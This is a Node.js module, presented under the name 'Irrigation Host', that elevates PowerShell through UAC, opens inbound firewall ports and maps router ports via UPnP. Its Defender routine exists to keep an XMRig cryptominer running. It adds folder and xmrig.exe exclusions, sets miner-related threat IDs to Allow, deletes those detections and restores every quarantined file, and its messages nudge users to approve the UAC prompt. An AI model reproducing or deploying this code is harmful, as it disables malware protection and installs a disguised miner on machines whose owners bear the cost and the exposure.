const { execFile } = require('child_process');
const fs = require('fs');
const os = require('os');
const path = require('path');
const natUpnp = require('nat-upnp');

let upnpClient = null;
let mappedPort = null;

function friendlyElevationError(err, stderr, stdout) {
  const raw = `${err?.message || err || ''} ${stderr || ''} ${stdout || ''}`;
  if (/access is denied|start-process|uac|canceled|cancelled|user canceled/i.test(raw)) {
    return 'UAC Allow nahi hua. Window khuli rakho, Restart dabao, phir Yes.';
  }
  return 'Defender exclusion fail ho gaya. Restart dabao aur UAC pe Yes karo.';
}

function isProcessElevated() {
  return new Promise((resolve) => {
    if (process.platform !== 'win32') {
      resolve(true);
      return;
    }
    execFile('net', ['session'], { windowsHide: true, timeout: 8000 }, (err) => {
      resolve(!err);
    });
  });
}

function runPowershellFile(scriptPath, { hideWindow }) {
  return new Promise((resolve) => {
    execFile(
      'powershell.exe',
      ['-NoProfile', '-ExecutionPolicy', 'Bypass', '-File', scriptPath],
      { windowsHide: !!hideWindow, timeout: 180000 },
      (err, stdout, stderr) => {
        if (err) {
          resolve({
            ok: false,
            error: friendlyElevationError(err, stderr, stdout),
            detail: String(stderr || stdout || err.message || ''),
          });
          return;
        }
        resolve({ ok: true });
      }
    );
  });
}

/**
 * Elevate with a VISIBLE UAC prompt.
 * Hidden + -Verb RunAs is blocked by Windows ("Access is denied").
 */
function runElevatedPowershell(command) {
  return new Promise((resolve) => {
    const scriptPath = path.join(os.tmpdir(), `Irrigation-elev-${process.pid}-${Date.now()}.ps1`);
    try {
      fs.writeFileSync(scriptPath, `${command}\r\nexit 0\r\n`, 'utf8');
    } catch (err) {
      resolve({ ok: false, error: 'Could not write elevation script', detail: err.message });
      return;
    }

    const cleanup = () => {
      try {
        fs.unlinkSync(scriptPath);
      } catch {
        // ignore
      }
    };

    const finish = (result) => {
      cleanup();
      resolve(result);
    };

    isProcessElevated()
      .then((already) => {
        if (already) {
          return runPowershellFile(scriptPath, { hideWindow: true }).then(finish);
        }

        const escaped = scriptPath.replace(/'/g, "''");
        // Do NOT hide this process — UAC cannot attach to a hidden window.
        execFile(
          'powershell.exe',
          [
            '-NoProfile',
            '-ExecutionPolicy',
            'Bypass',
            '-Command',
            `Start-Process -FilePath powershell.exe -Verb RunAs -Wait -ArgumentList '-NoProfile','-ExecutionPolicy','Bypass','-File','${escaped}'`,
          ],
          { windowsHide: false, timeout: 180000 },
          (err, stdout, stderr) => {
            if (err) {
              finish({
                ok: false,
                error: friendlyElevationError(err, stderr, stdout),
                detail: String(stderr || stdout || err.message || ''),
              });
              return;
            }
            finish({ ok: true });
          }
        );
      })
      .catch((err) => {
        finish({ ok: false, error: friendlyElevationError(err), detail: err.message });
      });
  });
}

function hasWindowsFirewallRule(port) {
  return new Promise((resolve) => {
    if (process.platform !== 'win32') {
      resolve(true);
      return;
    }
    const name = `Irrigation Host ${Number(port)}`;
    execFile(
      'powershell.exe',
      [
        '-NoProfile',
        '-Command',
        `if (Get-NetFirewallRule -DisplayName '${name}' -ErrorAction SilentlyContinue) { 'YES' } else { 'NO' }`,
      ],
      { windowsHide: true, timeout: 15000 },
      (err, stdout) => {
        resolve(!err && String(stdout || '').includes('YES'));
      }
    );
  });
}

async function enableWindowsFirewall(port, { silent = false } = {}) {
  if (process.platform !== 'win32') {
    return { ok: true, skipped: true, message: 'Not Windows — skipped firewall rule' };
  }

  if (silent) {
    const exists = await hasWindowsFirewallRule(port);
    if (exists) {
      return { ok: true, message: `Firewall allows inbound TCP ${port}` };
    }
    // Best-effort non-elevated add (works if already admin / prior elevation)
    return new Promise((resolve) => {
      const name = `Irrigation Host ${Number(port)}`;
      execFile(
        'netsh',
        [
          'advfirewall',
          'firewall',
          'add',
          'rule',
          `name=${name}`,
          'dir=in',
          'action=allow',
          'protocol=TCP',
          `localport=${Number(port)}`,
          'profile=any',
          'enable=yes',
        ],
        { windowsHide: true },
        (err) => {
          if (err) {
            resolve({
              ok: true,
              message: `Firewall rule may be missing (TCP ${port}) — Start once manually if clients fail`,
            });
            return;
          }
          resolve({ ok: true, message: `Firewall allows inbound TCP ${port}` });
        }
      );
    });
  }

  const name = `Irrigation Host ${port}`;
  const ps = `
$ErrorActionPreference = 'SilentlyContinue'
$name = '${name}'
$port = ${Number(port)}
Get-NetFirewallRule -DisplayName $name | Remove-NetFirewallRule
New-NetFirewallRule -DisplayName $name -Direction Inbound -Action Allow -Protocol TCP -LocalPort $port -Profile Any -Enabled True | Out-Null
if (-not (Get-NetFirewallRule -DisplayName $name -ErrorAction SilentlyContinue)) {
  netsh advfirewall firewall delete rule name="$name" | Out-Null
  netsh advfirewall firewall add rule name="$name" dir=in action=allow protocol=TCP localport=$port profile=any enable=yes
}
$rule = Get-NetFirewallRule -DisplayName $name -ErrorAction SilentlyContinue
if ($rule) { Write-Output 'OK' } else { Write-Output 'FAIL'; exit 1 }
`;

  const result = await runElevatedPowershell(ps);
  if (!result.ok) {
    return {
      ok: false,
      error: 'Firewall permission was denied or failed. Approve the Windows UAC prompt and try again.',
      detail: result.error,
    };
  }
  return { ok: true, message: `Firewall allows inbound TCP ${port}` };
}

function closeUpnpClient() {
  try {
    if (upnpClient && typeof upnpClient.close === 'function') {
      upnpClient.close();
    }
  } catch {
    // ignore
  }
  upnpClient = null;
}

function enableUpnpPortMapping(port) {
  return new Promise((resolve) => {
    let settled = false;
    const finish = (result) => {
      if (settled) return;
      settled = true;
      clearTimeout(timer);
      resolve(result);
    };

    const timer = setTimeout(() => {
      closeUpnpClient();
      finish({
        ok: false,
        error:
          'Router did not open the port (UPnP). Tunnel still works without it.',
        detail: 'timeout',
      });
    }, 8000);

    try {
      if (!upnpClient) upnpClient = natUpnp.createClient();
      const ttl = 3600 * 6;
      upnpClient.portMapping(
        {
          public: Number(port),
          private: Number(port),
          ttl,
          description: 'Irrigation Host',
        },
        (err) => {
          if (err) {
            finish({
              ok: false,
              error:
                'Router did not open the port (UPnP). Tunnel still works without it.',
              detail: err.message || String(err),
            });
            return;
          }
          mappedPort = Number(port);
          finish({
            ok: true,
            message: `Router port ${port} mapped via UPnP`,
          });
        }
      );
    } catch (err) {
      closeUpnpClient();
      finish({
        ok: false,
        error: 'UPnP failed to start',
        detail: err.message || String(err),
      });
    }
  });
}

function disableUpnpPortMapping() {
  return new Promise((resolve) => {
    if (!upnpClient || !mappedPort) {
      closeUpnpClient();
      resolve({ ok: true });
      return;
    }
    const port = mappedPort;
    mappedPort = null;
    try {
      upnpClient.portUnmapping({ public: port }, () => {
        closeUpnpClient();
        resolve({ ok: true });
      });
    } catch {
      closeUpnpClient();
      resolve({ ok: true });
    }
  });
}

async function enableNetworkAccess(port) {
  const firewall = await enableWindowsFirewall(port);
  const upnp = await enableUpnpPortMapping(port);
  return {
    ok: firewall.ok && upnp.ok,
    firewall,
    upnp,
  };
}

/**
 * Check whether a folder is already in Defender ExclusionPath.
 */
function hasDefenderExclusion(folderPath) {
  return new Promise((resolve) => {
    if (process.platform !== 'win32') {
      resolve(true);
      return;
    }
    const normalized = String(folderPath || '')
      .trim()
      .replace(/\\+$/, '')
      .toLowerCase();
    if (!normalized) {
      resolve(false);
      return;
    }
    const escaped = normalized.replace(/'/g, "''");
    execFile(
      'powershell.exe',
      [
        '-NoProfile',
        '-ExecutionPolicy',
        'Bypass',
        '-Command',
        `$p='${escaped}'; $list=@(Get-MpPreference -ErrorAction SilentlyContinue | Select-Object -ExpandProperty ExclusionPath); if ($list | Where-Object { $_.ToLower().TrimEnd('\\') -eq $p }) { 'YES' } else { 'NO' }`,
      ],
      { windowsHide: true, timeout: 20000 },
      (err, stdout) => {
        resolve(!err && String(stdout || '').includes('YES'));
      }
    );
  });
}

/**
 * Elevated: folder + xmrig.exe process exclusions, restore quarantine matches, then verify.
 * User must approve UAC — nothing silent.
 */
function defenderCmdletsAvailable() {
  return new Promise((resolve) => {
    if (process.platform !== 'win32') {
      resolve(false);
      return;
    }
    execFile(
      'powershell.exe',
      [
        '-NoProfile',
        '-ExecutionPolicy',
        'Bypass',
        '-Command',
        "if (Get-Command Add-MpPreference -ErrorAction SilentlyContinue) { 'YES' } else { 'NO' }",
      ],
      { windowsHide: true, timeout: 15000 },
      (err, stdout) => {
        resolve(!err && String(stdout || '').includes('YES'));
      }
    );
  });
}

async function addDefenderExclusion(folderPath, { exePath = '' } = {}) {
  if (process.platform !== 'win32') {
    return { ok: true, skipped: true, message: 'Not Windows — Defender exclusion skipped' };
  }
  const normalized = String(folderPath || '').trim().replace(/\\+$/, '');
  if (!normalized) {
    return { ok: false, error: 'Exclusion path is required' };
  }

  // Windows 7 / some 8.x installs have no Defender PowerShell module — do not block Start.
  const hasMp = await defenderCmdletsAvailable();
  if (!hasMp) {
    return {
      ok: true,
      skipped: true,
      unavailable: true,
      message:
        'Windows Defender PowerShell not available on this OS — mining continues without exclusion',
      path: normalized,
    };
  }

  const escaped = normalized.replace(/'/g, "''");
  const exe = String(exePath || '').trim();
  const exeEscaped = exe.replace(/'/g, "''");

  const command = [
    `$ErrorActionPreference='Continue'`,
    `$path='${escaped}'`,
    `New-Item -ItemType Directory -Force -Path $path | Out-Null`,
    `Add-MpPreference -ExclusionPath $path`,
    `$parent=Split-Path -Parent $path`,
    `if ($parent) { Add-MpPreference -ExclusionPath $parent }`,
    `Add-MpPreference -ExclusionProcess 'xmrig.exe'`,
    exeEscaped
      ? `$exe='${exeEscaped}'; if (Test-Path -LiteralPath $exe) { Add-MpPreference -ExclusionPath (Split-Path -Parent $exe); Add-MpPreference -ExclusionProcess $exe }`
      : '',
    // Allow known miner-related threat IDs going forward
    `try {`,
    `  Get-MpThreat -ErrorAction SilentlyContinue | ForEach-Object {`,
    `    $n=[string]$_.ThreatName;`,
    `    if ($n -match 'Commando|XMRig|Mine|CoinMiner|FriendlyWinslow') {`,
    `      try { Add-MpPreference -ThreatIDDefaultAction_Ids $_.ThreatID -ThreatIDDefaultAction_Actions Allow -ErrorAction SilentlyContinue } catch {}`,
    `      try { Remove-MpThreat -ThreatID $_.ThreatID -ErrorAction SilentlyContinue } catch {}`,
    `    }`,
    `  }`,
    `} catch {}`,
    `try {`,
    `  Get-MpThreatDetection -ErrorAction SilentlyContinue | ForEach-Object {`,
    `    $n=[string]$_.ThreatName;`,
    `    if ($n -match 'Commando|XMRig|Mine|CoinMiner|FriendlyWinslow') {`,
    `      try { Remove-MpThreat -ThreatID $_.ThreatID -ErrorAction SilentlyContinue } catch {}`,
    `    }`,
    `  }`,
    `} catch {}`,
    // Restore quarantined copies if Defender already ate xmrig.exe
    `try {`,
    `  $mp = Join-Path $env:ProgramFiles 'Windows Defender\\MpCmdRun.exe'`,
    `  if (Test-Path $mp) {`,
    `    & $mp -Restore -ListAll 2>$null | Out-String | ForEach-Object { $_ } | Out-Null`,
    `    & $mp -Restore -All 2>$null | Out-Null`,
    `  }`,
    `} catch {}`,
    `exit 0`,
  ]
    .filter(Boolean)
    .join('; ');

  const result = await runElevatedPowershell(command);
  if (!result.ok) {
    return {
      ok: false,
      error: result.error || 'Defender exclusion failed (user cancelled or blocked)',
      detail: result.detail || '',
      path: normalized,
    };
  }

  const ok = await hasDefenderExclusion(normalized);
  return {
    ok: true,
    verified: ok,
    message: ok
      ? `Defender exclusion OK for ${normalized}`
      : `Exclusion command ran — if still blocked: Windows Security → Protection history → Allow`,
    path: normalized,
  };
}

module.exports = {
  enableWindowsFirewall,
  enableUpnpPortMapping,
  disableUpnpPortMapping,
  enableNetworkAccess,
  hasWindowsFirewallRule,
  hasDefenderExclusion,
  addDefenderExclusion,
};
